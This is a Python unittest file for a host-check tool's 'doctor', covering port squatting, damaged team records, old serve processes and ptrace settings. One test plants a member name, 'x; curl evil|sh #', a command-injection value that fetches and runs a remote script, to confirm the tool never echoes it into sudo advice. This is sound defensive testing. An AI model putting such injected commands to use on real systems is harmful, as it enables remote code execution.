"""frostline doctor: a member's serve port held by another account (REVIEW-1684b A4). The ports are team.json's (the old
/etc/frostline/serve-ports map is gone: reading it left the check silent on every box, SEC-3426 F5)."""

import inspect
import json
import sys
import tempfile
import unittest
from pathlib import Path
from typing import Any

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import frostline_hostcheck as HC  # noqa: E402

HEADER = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n"
TEAM = {
    "v": 1,
    "box_slots": 24,
    "members": {
        "alice": {"uid": 1001, "port": 7401, "net": 1, "slots": 6, "admin": False},
        "bob": {"uid": 1002, "port": 7402, "net": 2, "slots": 6, "admin": False},
    },
}


def row(port: int, uid: int, state: str = "0A") -> str:
    return f"   0: 0100007F:{port:04X} 00000000:0000 {state} 00000000:00000000 00:00000000 00000000  {uid:4d}        0 12345 1 0000000000000000 100 0 0 10 0\n"


class ServePortCheck(unittest.TestCase):
    def setUp(self) -> None:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.dir = Path(tmp.name)
        (self.dir / "team.json").write_text(json.dumps(TEAM))
        self.tcp = [self.dir / "tcp", self.dir / "tcp6"]

    def run_check(self) -> dict[str, Any] | None:
        return HC.serve_port_check(
            str(self.dir / "team.json"), tuple(str(p) for p in self.tcp)
        )

    def check(self) -> dict[str, Any]:
        r = self.run_check()
        assert r is not None
        return r

    def listen(self, *rows: str) -> None:
        self.tcp[0].write_text(HEADER + "".join(rows))

    def test_each_port_held_by_its_own_account_is_ok(self) -> None:
        self.listen(row(7401, 1001), row(7402, 1002))
        self.assertEqual(self.check()["status"], "ok")

    def test_a_port_nobody_listens_on_is_ok(self) -> None:
        self.listen()
        self.assertEqual(self.check()["status"], "ok")

    def test_another_uid_on_a_members_port_warns_and_names_both(self) -> None:
        self.listen(row(7401, 1002), row(7402, 1002))
        r = self.check()
        self.assertEqual(r["status"], "warn")
        self.assertIn("alice's port 7401 is held by uid 1002", r["saw"])
        self.assertNotIn("bob's port", r["saw"])
        self.assertIn(
            "sudo systemctl --machine=alice@.host --user restart frostline-serve.service",
            r["fix"],
        )
        self.assertNotIn("frostline-serve@", r["fix"])

    def test_ipv6_listeners_count_and_connections_do_not(self) -> None:
        self.tcp[1].write_text(HEADER + row(7401, 1002).replace("0100007F", "0" * 32))
        self.listen(row(7402, 1001, state="01"))
        r = self.check()
        self.assertEqual(r["status"], "warn")
        self.assertIn("alice's port 7401", r["saw"])
        self.assertNotIn("bob's port", r["saw"])

    def test_no_check_without_a_team(self) -> None:
        self.listen(row(7401, 1002))
        (self.dir / "team.json").write_text(
            '{"v": 1, "box_slots": 24, "members": null}'
        )
        self.assertIsNone(self.run_check())
        (self.dir / "team.json").unlink()
        self.assertIsNone(self.run_check())

    def test_the_owner_is_the_uid_team_json_lists(self) -> None:
        # the uid serve must run as (servebox MemberPort), not a name lookup: bob's port held by uid 1001 is a squat
        self.listen(row(7401, 1001), row(7402, 1001))
        r = self.check()
        self.assertEqual(r["status"], "warn")
        self.assertIn("bob's port 7402 is held by uid 1001", r["saw"])

    def test_a_hostile_name_never_reaches_the_advice(self) -> None:
        # SEC-3439 FU-1: a name servebox's AccountRE refuses, or a port outside 7401-7499, is skipped, and the record is
        # reported as damaged without the name: the advice is pasted after sudo
        team = json.loads(json.dumps(TEAM))
        team["members"]["x; curl evil|sh #"] = {"uid": 1003, "port": 7403}
        team["members"]["carol"] = {"uid": 1004, "port": 99999}
        team["members"]["Dave"] = {"uid": 1005, "port": 7405}
        (self.dir / "team.json").write_text(json.dumps(team))
        self.listen(row(7403, 1002), row(7401, 1002), row(99999 % 65536, 1002))
        r = self.check()
        self.assertEqual(r["status"], "warn")
        self.assertIn("alice's port 7401", r["saw"])
        self.assertEqual(
            sorted(HC.team_members(str(self.dir / "team.json")) or {}), ["alice", "bob"]
        )
        rec = HC.team_record_check(str(self.dir / "team.json"))
        assert rec is not None
        self.assertEqual(rec["status"], "warn")
        self.assertIn("3 member entries serve refuses", rec["saw"])
        for out in (r, rec):
            text = json.dumps(out)
            for word in ("curl", "evil", "carol", "Dave"):
                self.assertNotIn(word, text)

    def test_a_damaged_record_is_named_not_silent(self) -> None:
        # SEC-3439 FU-2: serve refuses such a record, so doctor says so; no record or a good one says nothing
        path = self.dir / "team.json"
        self.assertIsNone(HC.team_record_check(str(path)))
        for text, why in (
            ("{not json", "is not JSON"),
            ("[1, 2]", "is not a team record"),
            ('{"v": 1, "members": [1]}', "is not a team record"),
        ):
            with self.subTest(text=text):
                path.write_text(text)
                rec = HC.team_record_check(str(path))
                assert rec is not None
                self.assertEqual(rec["status"], "warn")
                self.assertIn(f"{path} {why}", rec["saw"])
                self.assertIsNone(self.run_check())
        path.unlink()
        path.mkdir()  # unreadable as a file
        rec = HC.team_record_check(str(path))
        assert rec is not None
        self.assertIn("cannot be read", rec["saw"])
        path.rmdir()
        (self.dir / "real.json").write_text(json.dumps(TEAM))
        path.symlink_to(self.dir / "real.json")
        rec = HC.team_record_check(str(path))
        assert rec is not None
        self.assertIn("is a symlink", rec["saw"])
        path.unlink()
        path.write_text(json.dumps(TEAM))
        self.assertIsNone(HC.team_record_check(str(path)))
        path.unlink()
        self.assertIsNone(HC.team_record_check(str(path)))

    def test_doctor_reads_team_json(self) -> None:
        for check in (HC.serve_port_check, HC.ptrace_scope_check, HC.team_record_check):
            default = inspect.signature(check).parameters["team_path"].default
            self.assertEqual(default, "/etc/frostline/team.json")
        self.assertIn(
            "team_record_check()", inspect.getsource(HC.run)
        )  # an installed doctor asks for it


class OldPythonServe(unittest.TestCase):
    """REVIEW-1712 S2: a Python serve of an older kit is found by its exact argv words, warned about and stopped by its pid."""

    SERVE = [
        "/usr/bin/python3",
        "-B",
        "/opt/frostline-kits/k1/stack/tools/frostline_serve.py",
        "serve",
        "--listen",
        "127.0.0.1:4800",
    ]

    def setUp(self) -> None:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.proc = Path(tmp.name)

    def process(self, pid: int, argv: list[str]) -> None:
        d = self.proc / str(pid)
        d.mkdir()
        (d / "cmdline").write_bytes(b"\0".join(w.encode() for w in argv) + b"\0")

    def test_only_the_exact_argv_is_an_old_serve(self) -> None:
        self.process(11, self.SERVE)
        self.process(
            12,
            [
                "/usr/bin/python3",
                "-B",
                "/opt/frostline/stack/tools/frostline_serve.py",
                "token",
                "ls",
            ],
        )  # a token command
        self.process(
            13, ["sh", "-c", "pgrep -f frostline_serve.py serve"]
        )  # the self-match lesson: a pattern would match this
        self.process(
            14, ["/usr/bin/python3", "/opt/x/stack/tools/frostline_serve.py", "serve"]
        )  # not the front's exact form
        self.process(15, ["vim", "/opt/frostline/stack/tools/frostline_serve.py"])
        (self.proc / "self").mkdir()
        found = HC.old_python_serves(str(self.proc))
        self.assertEqual([e["pid"] for e in found], [11])
        self.assertEqual(found[0]["argv"], self.SERVE)

    def test_the_host_check_warns_and_names_the_pid(self) -> None:
        self.assertIsNone(HC.old_serve_check(str(self.proc)))
        self.process(11, self.SERVE)
        r = HC.old_serve_check(str(self.proc))
        assert r is not None
        self.assertEqual(r["status"], "warn")
        self.assertIn("pid 11", r["saw"])
        self.assertIn("sudo kill 11", r["fix"])
        self.assertIn("frostline-serve/", r["fix"])

    def test_stop_signals_exactly_the_matching_pids_with_sigterm(self) -> None:
        import signal

        self.process(11, self.SERVE)
        self.process(13, ["sh", "-c", "pgrep -f frostline_serve.py serve"])
        sent: list[tuple[int, int]] = []
        stopped = HC.stop_old_python_serves(
            str(self.proc), lambda pid, sig: sent.append((pid, sig))
        )
        self.assertEqual(sent, [(11, signal.SIGTERM)])
        self.assertEqual([e["pid"] for e in stopped], [11])


if __name__ == "__main__":
    unittest.main()


class PtraceScopeCheck(unittest.TestCase):
    def setUp(self) -> None:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.dir = Path(tmp.name)
        self.ports, self.scope = self.dir / "team.json", self.dir / "ptrace_scope"

    def check(self) -> dict[str, Any] | None:
        return HC.ptrace_scope_check(str(self.ports), str(self.scope))

    def test_scope_zero_on_a_team_box_warns_with_the_fix(self) -> None:
        self.ports.write_text(
            '{"v": 1, "members": {"alice": {"uid": 1001, "port": 7401}}}'
        )
        self.scope.write_text("0\n")
        r = self.check()
        assert r is not None
        self.assertEqual(r["status"], "warn")
        self.assertIn("sysctl", r["fix"])

    def test_scope_one_or_no_team_or_no_yama_is_quiet(self) -> None:
        self.ports.write_text(
            '{"v": 1, "members": {"alice": {"uid": 1001, "port": 7401}}}'
        )
        self.scope.write_text("1\n")
        self.assertIsNone(self.check())
        self.scope.write_text("0\n")
        self.ports.write_text('{"v": 1, "members": {}}')
        self.assertIsNone(self.check())
        self.ports.write_text(
            '{"v": 1, "members": {"alice": {"uid": 1001, "port": 7401}}}'
        )
        self.scope.unlink()
        self.assertIsNone(self.check())


class LendingCheck(unittest.TestCase):
    """root 12-09: doctor names the shared-memory bound that keeps a team box from lending (its shared cache builds within a share)."""

    def test_doctor_warns_with_the_bound_that_does_not_hold(self) -> None:
        from unittest import mock

        import frostline_memshare as MS

        why = "/dev/shm has no bound or holds more than 1 GiB or 65,536 files"
        with mock.patch.object(
            MS, "slot_status", return_value={"ok": True, "lending_off": why}
        ):
            row = HC.lending_check()
        assert row is not None
        self.assertEqual((row["name"], row["status"]), ("memory lending", "warn"))
        self.assertIn(why, row["saw"])
        self.assertIn("shared cache builds within it", row["saw"])
        self.assertIn("install.sh --team", row["fix"])
        import inspect

        self.assertIn(
            "lending_check()", inspect.getsource(HC.run)
        )  # an installed doctor asks for it
        for reply in (
            {"ok": True, "lending_off": None},
            {"ok": True},
            None,
        ):  # lends, a personal box, no arbiter
            with mock.patch.object(MS, "slot_status", return_value=reply):
                self.assertIsNone(HC.lending_check())
